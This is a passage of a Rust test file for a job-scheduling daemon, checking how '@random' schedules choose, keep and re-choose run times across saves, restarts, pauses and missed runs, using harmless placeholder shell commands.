    if chrono::Local::now().hour() < 12 { ("20:00-22:00", 20..22) } else { ("02:00-04:00", 2..4) }
}

fn random_job(d: &Daemon, id: &str, schedule: &str, command: &str) -> Value {
    json!({"id": id, "schedule": schedule, "kind": "shell", "command": command, "dir": d.dir()})
}

fn time(v: &Value) -> chrono::DateTime<chrono::Local> {
    let text = v.as_str().unwrap_or_else(|| panic!("not a time: {v}"));
    chrono::DateTime::parse_from_rfc3339(text).unwrap().with_timezone(&chrono::Local)
}

fn next_run(d: &Daemon, id: &str) -> chrono::DateTime<chrono::Local> {
    time(&d.ok("get_job", json!({"id": id}))["job"]["next_run"])
}

#[test]
fn a_random_job_gets_its_time_when_it_is_saved_and_keeps_it() {
    use chrono::Timelike;
    let d = Daemon::start();
    let (window, hours) = far_window();
    let schedule = format!("@random 4/day gap 20m {window}");
    let job = d.ok("set_job", json!({"job": random_job(&d, "posts", &schedule, "true")}))["job"].clone();
    let words = job["schedule_text"].as_str().unwrap();
    assert!(words.starts_with("4 times a day at random times, at least 20 minutes apart, between "), "{words}");
    let next = time(&job["next_run"]);
    let now = chrono::Local::now();
    assert!(next > now && next < now + chrono::Duration::days(1), "{next}");
    assert!(hours.contains(&next.hour()) && next.second() == 0, "{next} is not a minute in {window}");

    // A random schedule has no list of times.
    let preview = d.ok("preview_schedule", json!({"schedule": "@random 4/day gap 3h"}));
    assert_eq!(preview["description"], "4 times a day at random times, at least 3 hours apart");
    assert_eq!(preview["next"], json!([]));

    // The same schedule keeps its time: the job saved again, turned off and on, paused and resumed.
    let saved = d.ok("set_job", json!({"job": random_job(&d, "posts", &schedule, "echo changed"), "replace": true}));
    assert_eq!(time(&saved["job"]["next_run"]), next);
    let off = d.ok("set_job_enabled", json!({"id": "posts", "enabled": false}))["job"].clone();
    assert!(off.get("next_run").is_none(), "{off}");
    assert_eq!(time(&d.ok("set_job_enabled", json!({"id": "posts", "enabled": true}))["job"]["next_run"]), next);
    d.ok("set_config", json!({"paused": true}));
    d.ok("set_config", json!({"paused": false}));
    assert_eq!(next_run(&d, "posts"), next);

    // A run someone asks for is outside the schedule.
    let manual = d.ok("run_job", json!({"id": "posts"}))["run"]["id"].as_str().unwrap().to_string();
    d.wait_status(&manual, "succeeded");
    assert_eq!(next_run(&d, "posts"), next);

    // A restart does not choose again.
    let d = Daemon::start_in(d.stop());
    assert_eq!(next_run(&d, "posts"), next);
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(next_run(&d, "posts"), next);
    assert_eq!(d.ok("list_runs", json!({"job_id": "posts"}))["runs"].as_array().unwrap().len(), 1);
}

#[test]
fn the_next_random_time_is_chosen_when_the_run_ends() {
    use chrono::Timelike;
    let d = Daemon::start();
    let (window, hours) = far_window();
    let schedule = format!("@random 3/day gap 30m {window}");
    let first = time(&d.ok("set_job", json!({"job": random_job(&d, "posts", &schedule, "sleep 1")}))["job"]["next_run"]);

    // The chosen time runs now.
    let run = d.ok("run_job", json!({"id": "posts", "early": true}))["run"].clone();
    assert_eq!(run["trigger"], "early");
    assert_eq!(time(&run["due_at"]), first);
    let id = run["id"].as_str().unwrap();
    d.wait_status(id, "running");
    // While it runs, the job has no next time: its end is not known.
    std::thread::sleep(Duration::from_millis(200));
    let job = d.ok("get_job", json!({"id": "posts"}))["job"].clone();
    assert!(job.get("next_run").is_none(), "{job}");

    let done = d.wait_status(id, "succeeded");
    let next = next_run(&d, "posts");
    assert!(next >= time(&done["ended_at"]) + chrono::Duration::minutes(30), "{next} is less than the gap after {}", done["ended_at"]);
    assert!(hours.contains(&next.hour()), "{next} is not in {window}");
    let log = d.ok("get_run_log", json!({"run_id": id}))["text"].as_str().unwrap().to_string();
    let line = format!("# the next run is at {}, chosen at random", next.format("%Y-%m-%d %H:%M"));
    assert!(log.contains(&line), "{log}");

    // The new time is kept over a restart, and the early run is not run again.
    let d = Daemon::start_in(d.stop());
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(next_run(&d, "posts"), next);
    assert_eq!(d.ok("list_runs", json!({"job_id": "posts"}))["runs"].as_array().unwrap().len(), 1);
}

/// Random jobs whose chosen time passed an hour ago, while the daemon was stopped.
fn write_passed_random_jobs(home: &Path, config: Value) {
    let dir = home.to_string_lossy().into_owned();
    let schedule = format!("@random 2/day gap 10m {}", far_window().0);
    let job = |id: &str, catch_up: bool| json!({"id": id, "schedule": schedule, "kind": "shell", "command": "true", "dir": dir, "catch_up": catch_up});
    let passed = (chrono::Local::now() - chrono::Duration::hours(1)).fixed_offset().to_rfc3339();
    let jobs = json!({"version": 1, "jobs": [job("caught", true), job("missed", false)], "chosen": {"caught": passed, "missed": passed}});
    std::fs::write(home.join("jobs.json"), jobs.to_string()).unwrap();
    std::fs::write(home.join("config.json"), config.to_string()).unwrap();
}

#[test]
fn a_random_time_missed_while_stopped_is_caught_up_and_a_new_one_is_chosen() {
    let home = tempfile::tempdir().unwrap();
    write_passed_random_jobs(home.path(), json!({}));
    let d = Daemon::start_in(home);
    wait_for(|| d.ok("list_runs", json!({"job_id": "caught"}))["runs"].as_array().unwrap().len() == 1, "the catch-up run");
    let run = d.ok("list_runs", json!({"job_id": "caught"}))["runs"][0].clone();
    assert_eq!(run["trigger"], "catch_up");
    d.wait_status(run["id"].as_str().unwrap(), "succeeded");
    assert!(next_run(&d, "caught") > chrono::Local::now());
    // Without catch_up the time is given up: no run, and a new time.
    assert!(next_run(&d, "missed") > chrono::Local::now());
    assert_eq!(d.ok("list_runs", json!({"job_id": "missed"}))["runs"], json!([]));
    // Each passed time gave one run at most.
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(d.ok("list_runs", json!({}))["runs"].as_array().unwrap().len(), 1);
}

#[test]
fn a_random_time_that_passes_while_paused_starts_no_run() {
    let home = tempfile::tempdir().unwrap();
    write_passed_random_jobs(home.path(), json!({"paused": true}));
    let d = Daemon::start_in(home);
    std::thread::sleep(Duration::from_millis(500));
    assert_eq!(d.ok("list_runs", json!({}))["runs"], json!([]));
    let next = next_run(&d, "caught");
    assert!(next > chrono::Local::now());
    // The new time waits for the resume as it is.
    d.ok("set_config", json!({"paused": false}));
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(next_run(&d, "caught"), next);
    assert_eq!(d.ok("list_runs", json!({}))["runs"], json!([]));
}

#[test]
fn a_random_schedule_that_cannot_fit_is_refused() {
    let d = Daemon::start();
    let e = d.call("set_job", json!({"job": random_job(&d, "posts", "@random 4/day gap 8h", "true")})).unwrap_err();
    assert_eq!(e["code"], "invalid");
    assert!(e["message"].as_str().unwrap().contains("cannot fit 4 runs that are 8 hours apart into a day"), "{e}");
    // A random job is not a monitor: it takes no restart policy.
    let mut job = random_job(&d, "posts", "@random 1/day", "true");
    job["restart"] = json!({});
    assert!(d.call("set_job", json!({"job": job})).unwrap_err()["message"].as_str().unwrap().contains("@always"));
}
